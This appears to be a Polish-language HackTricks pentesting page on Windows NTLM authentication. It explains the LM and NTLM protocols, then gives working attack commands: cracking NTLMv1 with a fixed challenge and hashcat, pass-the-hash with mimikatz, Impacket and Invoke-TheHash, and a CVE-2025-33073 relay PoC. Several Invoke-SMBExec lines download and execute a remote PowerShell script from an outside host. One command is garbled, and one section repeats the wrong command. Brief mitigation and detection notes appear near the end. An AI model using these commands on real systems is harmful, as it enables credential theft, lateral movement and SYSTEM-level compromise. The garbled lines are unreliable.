# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

W środowiskach, w których działają **Windows XP i Server 2003** , używane są skróty LM (Lan Manager), choć powszechnie wiadomo, że można je łatwo złamać. Określony skrót LM, `AAD3B435B51404EEAAD3B435B51404EE`, oznacza, że LM nie jest używany — jest to skrót pustego ciągu.

Domyślnie główną metodą jest protokół uwierzytelniania **Kerberos** . NTLM (NT LAN Manager) jest używany w określonych sytuacjach: gdy nie ma usługi Active Directory, domena nie istnieje, Kerberos nie działa z powodu nieprawidłowej konfiguracji lub gdy połączenie jest nawiązywane przy użyciu adresu IP zamiast prawidłowej nazwy hosta.

Obecność nagłówka **„NTLMSSP”** w pakietach sieciowych wskazuje na proces uwierzytelniania NTLM.

Obsługę protokołów uwierzytelniania LM, NTLMv1 i NTLMv2 zapewnia określona biblioteka DLL znajdująca się w lokalizacji `%windir%\Windows\System32\msv1\_0.dll`.

**Najważniejsze informacje**:

- Skróty LM są podatne na ataki, a pusty skrót LM (`AAD3B435B51404EEAAD3B435B51404EE`) oznacza, że LM nie jest używany.
- Kerberos jest domyślną metodą uwierzytelniania, a NTLM jest używany tylko w określonych warunkach.
- Pakiety uwierzytelniania NTLM można rozpoznać po nagłówku „NTLMSSP”.
- Protokoły LM, NTLMv1 i NTLMv2 są obsługiwane przez plik systemowy `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 i NTLMv2

Możesz sprawdzić i skonfigurować używany protokół:

### <span class="translation-source-anchor" id="gui"></span>Interfejs graficzny

Uruchom _secpol.msc_ -> Zasady lokalne -> Opcje zabezpieczeń -> Zabezpieczenia sieci: poziom uwierzytelniania LAN Manager. Dostępnych jest 6 poziomów (od 0 do 5).

![LM, NTLMv1 i NTLMv2 — interfejs graficzny: uruchom secpol.msc — Zasady lokalne — Opcje zabezpieczeń — Zabezpieczenia sieci: poziom uwierzytelniania LAN Manager. Dostępnych jest 6 poziomów (od 0 do 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Rejestr

Ustawi to poziom 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Możliwe wartości:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Podstawowy schemat uwierzytelniania domeny NTLM

1. **Użytkownik** podaje swoje **dane uwierzytelniające**
2. Komputer kliencki **wysyła żądanie uwierzytelnienia** , przesyłając **nazwę domeny** i **nazwę użytkownika**
3. **Serwer** wysyła **wyzwanie**
4. **Klient szyfruje** **wyzwanie** za pomocą skrótu hasła jako klucza i wysyła je jako odpowiedź
5. **Serwer wysyła** do **kontrolera domeny** **nazwę domeny, nazwę użytkownika, wyzwanie i odpowiedź**. Jeśli **nie skonfigurowano** usługi Active Directory lub nazwa domeny jest taka sama jak nazwa serwera, poświadczenia są **weryfikowane lokalnie**.
6. **Kontroler domeny sprawdza, czy wszystko się zgadza** , i wysyła informacje do serwera

**Serwer** i **kontroler domeny** mogą utworzyć **bezpieczny kanał** za pośrednictwem serwera **Netlogon** , ponieważ kontroler domeny zna hasło serwera (znajduje się ono w bazie danych **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Schemat lokalnego uwierzytelniania NTLM

Uwierzytelnianie przebiega tak jak opisano **wcześniej, ale** **serwer** zna **skrót hasła użytkownika** , który próbuje się uwierzytelnić; jest on zapisany w pliku **SAM** . Zamiast pytać kontroler domeny, **serwer sam sprawdza** , czy użytkownik może się uwierzytelnić.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Wyzwanie NTLMv1

**Długość wyzwania wynosi 8 bajtów** , a **odpowiedź ma długość 24 bajtów** .

**Skrót NT (16 bajtów)** jest dzielony na **3 części po 7 bajtów każda** (7B + 7B + (2B+0x00\*5)): **ostatnia część jest dopełniana zerami**. Następnie **wyzwanie** jest **szyfrowane osobno** każdą z części, a **uzyskane** zaszyfrowane bajty są **łączone**. Łącznie: 8B + 8B + 8B = 24 bajty.

**Problemy**:

- Brak **losowości**
- Każdą z 3 części można **zaatakować osobno** , aby znaleźć skrót NT
- **DES można złamać**
- Trzeci klucz zawsze składa się z **5 zer**.
- Przy **tym samym wyzwaniu** **odpowiedź** będzie **taka sama**. Możesz więc wysłać ofierze jako **wyzwanie** ciąg „**1122334455667788**” i zaatakować odpowiedź za pomocą **wstępnie obliczonych tęczowych tablic**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Atak na NTLMv1

Delegowanie bez ograniczeń jest rzadziej spotykane we współczesnych środowiskach, ale dostępna usługa **Bufor wydruku** może nadal zostać wykorzystana do wymuszenia uwierzytelnienia na takim hoście.

Możesz wykorzystać niektóre poświadczenia lub sesje, do których masz już dostęp w AD, aby **poprosić drukarkę o uwierzytelnienie** wobec **hosta pod twoją kontrolą**. Następnie, używając `metasploit auxiliary/server/capture/smb` lub `responder`, możesz **ustawić wyzwanie uwierzytelniające na 1122334455667788**, przechwycić próbę uwierzytelnienia, a jeśli użyto **NTLMv1** , będzie można **złamać hasło**.\
Jeśli używasz `responder`, możesz spróbować **użyć flagi `--lm`** , aby spróbować **obniżyć poziom** **uwierzytelniania**.\
_Pamiętaj, że w przypadku tej techniki uwierzytelnianie musi odbywać się przy użyciu NTLMv1 (NTLMv2 nie jest obsługiwane)._

Pamiętaj, że drukarka użyje podczas uwierzytelniania konta komputera, a konta komputerów mają **długie i losowe hasła** , których **prawdopodobnie nie uda Ci się złamać** przy użyciu typowych **słowników**. Jednak uwierzytelnianie **NTLMv1** **wykorzystuje DES** ([więcej informacji tutaj](#ntlmv1-challenge)), więc przy użyciu usług specjalizujących się w łamaniu DES można je złamać (można na przykład skorzystać z [https://crack.sh/](https://crack.sh) lub [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Atak na NTLMv1 przy użyciu hashcat

NTLMv1 można też zaatakować za pomocą narzędzia [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), które konwertuje przechwycone komunikaty NTLMv1 do formatów odpowiednich dla Hashcat.<sup>[[1]](#references)</sup>

Polecenie

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

wyświetli poniższy wynik:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Utwórz plik zawierający:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Uruchom hashcat (najlepiej w rozproszeniu za pomocą narzędzia takiego jak hashtopolis), ponieważ w przeciwnym razie potrwa to kilka dni.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

W tym przypadku znamy hasło — to password — więc na potrzeby demonstracji pójdziemy na skróty:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Teraz musimy użyć narzędzi hashcat-utilities, aby przekształcić złamane klucze DES na części skrótu NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Na koniec ostatnia część:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Połącz je:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Wyzwanie NTLMv2

**Długość wyzwania wynosi 8 bajtów** i **wysyłane są 2 odpowiedzi**: jedna ma długość **24 bajtów** , a długość **drugiej** jest **zmienna**.

**Pierwsza odpowiedź** jest tworzona przez zaszyfrowanie za pomocą **HMAC_MD5** **ciągu** złożonego z **klienta i domeny** oraz użycie jako **klucza** **skrótu MD4** **skrótu NT**. Następnie **wynik** zostanie użyty jako **klucz** do zaszyfrowania **wyzwania** za pomocą **HMAC_MD5** . Do tego **zostanie dodane 8-bajtowe wyzwanie klienta**. Łącznie: 24 B.

**Druga odpowiedź** jest tworzona z użyciem **kilku wartości** (nowego wyzwania klienta, **znacznika czasu** zapobiegającego **atakom powtórzeniowym**...).

Jeśli masz **plik PCAP zawierający udaną wymianę uwierzytelniającą**, wyodrębnij domenę, nazwę użytkownika, wyzwanie serwera i odpowiedź NTLMv2, sformatuj przechwycone dane na potrzeby Hashcat i użyj trybu `5600`, aby spróbować odzyskać hasło. Zarchiwizowany praktyczny opis nadal zawiera procedurę wyodrębniania pól pakietu, natomiast przykłady Hashcat określają obecnie akceptowany format.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Atak z użyciem skrótu hasła

**Gdy masz już skrót ofiary**, możesz go użyć, aby się pod nią **podszyć** .\
Musisz użyć **narzędzia** , które **przeprowadzi** **uwierzytelnianie NTLM przy użyciu** tego **skrótu**, **albo** możesz utworzyć nowy **sessionlogon** i **wstrzyknąć** ten **skrót** do **LSASS**, aby przy każdym **uwierzytelnianiu NTLM** używany był ten **skrót.** To właśnie robi mimikatz.

**Pamiętaj, że ataki Pass-the-Hash można przeprowadzać również przy użyciu kont komputerów.**

### **Mimikatz**

**Uruchom jako administrator**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Uruchamia to proces jako bieżący użytkownik lokalny, a LSASS przypisuje podane poświadczenia do jego wychodzącego logowania sieciowego. Następnie możesz uzyskiwać dostęp do zasobów sieciowych jako podany użytkownik, podobnie jak w przypadku `runas /netonly`, bez znajomości hasła w postaci jawnej.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash z Linuksa

Możesz uzyskać możliwość wykonywania kodu na komputerach z systemem Windows, używając Pass-the-Hash z Linuksa.\
[**Zobacz praktyczne przykłady wykonywania poleceń Pass-the-Hash za pomocą Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Skompilowane narzędzia Impacket dla systemu Windows

Możesz pobrać[ pliki binarne Impacket dla systemu Windows tutaj](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (W tym przypadku musisz podać polecenie; cmd.exe i powershell.exe nie nadają się do uzyskania interaktywnej powłoki)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Dostępnych jest wiele innych plików binarnych Impacket...

### Invoke-TheHash

Skrypty PowerShell możesz pobrać stąd: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Ta funkcja łączy poprzednie tryby. Możesz wskazać **wiele hostów**, wykluczyć wybrane cele i wybrać _SMBExec, WMIExec, SMBClient_ lub _SMBEnum_. Jeśli wybierzesz **SMBExec** lub **WMIExec** bez parametru _**Command**_ , narzędzie jedynie sprawdzi, czy masz wystarczające uprawnienia.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: uwierzytelnianie z użyciem skrótu](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Edytor poświadczeń systemu Windows (WCE)

**Wymaga uruchomienia jako administrator**

To narzędzie wykonuje te same czynności co mimikatz (modyfikuje pamięć LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Ręczne zdalne wykonanie poleceń w systemie Windows przy użyciu nazwy użytkownika i hasła


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Wyodrębnianie poświadczeń z hosta Windows

Więcej informacji znajdziesz w artykule [**Kradzież poświadczeń systemu Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Atak Internal Monologue

Atak Internal Monologue to potajemna technika wyodrębniania poświadczeń, która pozwala atakującemu pozyskać skróty NTLM z komputera ofiary **bez bezpośredniej interakcji z procesem LSASS**. W przeciwieństwie do Mimikatz, który odczytuje skróty bezpośrednio z pamięci i jest często blokowany przez rozwiązania zabezpieczające punkty końcowe lub Credential Guard, ten atak wykorzystuje **lokalne wywołania pakietu uwierzytelniania NTLM (MSV1_0) za pośrednictwem interfejsu SSPI (Security Support Provider Interface)**. Atakujący najpierw **obniża ustawienia NTLM** (np. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic), aby zezwolić na użycie NetNTLMv1. Następnie podszywa się pod istniejące tokeny użytkowników uzyskane z uruchomionych procesów i lokalnie wywołuje uwierzytelnianie NTLM, aby wygenerować odpowiedzi NetNTLMv1 przy użyciu znanego wyzwania.<sup>[[4]](#references)</sup>

Po przechwyceniu tych odpowiedzi NetNTLMv1 atakujący może szybko odzyskać oryginalne skróty NTLM za pomocą **wstępnie obliczonych tęczowych tablic**, co umożliwia dalsze ataki Pass-the-Hash w celu przemieszczania się w sieci. Co istotne, atak Internal Monologue pozostaje trudny do wykrycia, ponieważ nie generuje ruchu sieciowego, nie wstrzykuje kodu ani nie wywołuje bezpośredniego zrzutu pamięci, przez co trudniej go wykryć obrońcom niż tradycyjne metody, takie jak Mimikatz.

Jeśli NetNTLMv1 nie jest akceptowany z powodu wymuszonych zasad bezpieczeństwa, atakujący może nie zdołać uzyskać odpowiedzi NetNTLMv1.

Aby poradzić sobie z tym przypadkiem, zaktualizowano narzędzie Internal Monologue: dynamicznie pozyskuje ono token serwera za pomocą `AcceptSecurityContext()`, aby mimo niepowodzenia NetNTLMv1 nadal **przechwytywać odpowiedzi NetNTLMv2** . NetNTLMv2 jest znacznie trudniejszy do złamania, ale w ograniczonych przypadkach nadal umożliwia ataki przekaźnikowe lub łamanie metodą brute force w trybie offline.

Kod PoC znajdziesz w **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Przekaźnik NTLM i Responder

**Więcej informacji o tym, jak przeprowadzić te ataki, znajdziesz w szczegółowym przewodniku:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Parsowanie wyzwań NTLM z przechwyconego ruchu sieciowego

**Możesz użyć** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM i Kerberos: *odbicie* przez serializowane SPN (CVE-2025-33073)

System Windows zawiera kilka mechanizmów ograniczających, które mają zapobiegać atakom typu *odbicie* , w których uwierzytelnianie NTLM (lub Kerberos) rozpoczęte na hoście jest przekazywane z powrotem do **tego samego** hosta w celu uzyskania uprawnień SYSTEM.  

Microsoft zablokował większość publicznie znanych łańcuchów ataków za pomocą MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) i późniejszych poprawek, jednak **CVE-2025-33073** pokazuje, że zabezpieczenia nadal można obejść, wykorzystując sposób, w jaki **klient SMB skraca nazwy SPN (Service Principal Names)** zawierające *marshalled* (serializowane) informacje o celu.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>W skrócie: na czym polega błąd
1. Atakujący rejestruje **rekord DNS typu A** , którego etykieta koduje marshalled SPN, np.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Ofiara zostaje zmuszona do uwierzytelnienia się względem tej nazwy hosta (PetitPotam, DFSCoerce itp.).
3. Gdy klient SMB przekazuje ciąg docelowy `cifs/srv11UWhRCAAAAA…` do `lsasrv!LsapCheckMarshalledTargetInfo`, wywołanie `CredUnmarshalTargetInfo` **usuwa** serializowany blob, pozostawiając **`cifs/srv1`**.
4. `msv1_0!SspIsTargetLocalhost` (lub odpowiednik Kerberos) uznaje teraz cel za *localhost* , ponieważ krótka część nazwy hosta jest zgodna z nazwą komputera (`SRV1`).
5. W rezultacie serwer ustawia `NTLMSSP_NEGOTIATE_LOCAL_CALL` i wstrzykuje do kontekstu **token dostępu SYSTEM procesu LSASS** (w przypadku Kerberos tworzony jest klucz podsesji oznaczony jako SYSTEM).
6. Przekazanie tego uwierzytelnienia za pomocą `ntlmrelayx.py` **lub** `krbrelayx.py` zapewnia pełne uprawnienia SYSTEM w tym samym hoście.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Szybki PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Poprawka i środki zaradcze
* Poprawka KB dodająca zabezpieczenie przed **CVE-2025-33073** wprowadza kontrolę w `mrxsmb.sys::SmbCeCreateSrvCall`, która blokuje każde połączenie SMB, którego cel zawiera marshalled informacje (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Włącz **podpisywanie SMB** dla celów ataków typu relay przez SMB. W przypadku innych celów sprawdź wymagania dotyczące podpisywania lub Extended Protection właściwe dla danego protokołu oraz poziom poprawek; samo podpisywanie SMB nie przesądza o możliwości ataku relay na WinRM przez HTTPS.
* Monitoruj rekordy DNS przypominające `*<base64>...*` i blokuj wektory wymuszania uwierzytelnienia (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Pomysły na wykrywanie
* Przechwycenia ruchu sieciowego z `NTLMSSP_NEGOTIATE_LOCAL_CALL`, w których adres IP klienta ≠ adres IP serwera.
* Żądania Kerberos AP-REQ zawierające klucz podsesji i nazwę główną klienta równą nazwie hosta.
* Logowania SYSTEM odnotowane w zdarzeniach systemu Windows 4624/4648, po których natychmiast następują zdalne zapisy SMB z tego samego hosta.<sup>[[5]](#references)</sup>

Serializowana nazwa DNS w informacjach o celu może również skierować wymuszone uwierzytelnienie do atakującego w celu przeprowadzenia **ataku relay między protokołami** na punkt końcowy rejestracji internetowej AD CS. Jest to odrębny scenariusz od odbicia do tego samego hosta: [warunki rejestracji ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), uprawnienia do zapisu DNS, ścieżkę wymuszania uwierzytelnienia i poziom poprawek celu należy ocenić niezależnie.

Informacje o wariancie lokalnego odbicia z **marca 2026 r.** , który wykorzystuje **dowolne porty SMB** i **ponowne użycie połączenia TCP** , aby uzyskać dostęp jako `NT AUTHORITY\SYSTEM`, znajdziesz tutaj:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła
- [1] [evilmog/ntlmv1-multi – wielofunkcyjne narzędzie NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Przykładowe hashe Hashcat – NetNTLMv2 (tryb 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – narzędzia PowerShell do Pass the Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Atak Internal Monologue: pozyskiwanie skrótów NTLM bez dostępu do LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [Odbicie NTLM nie żyje, niech żyje odbicie NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Łamanie skrótu NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
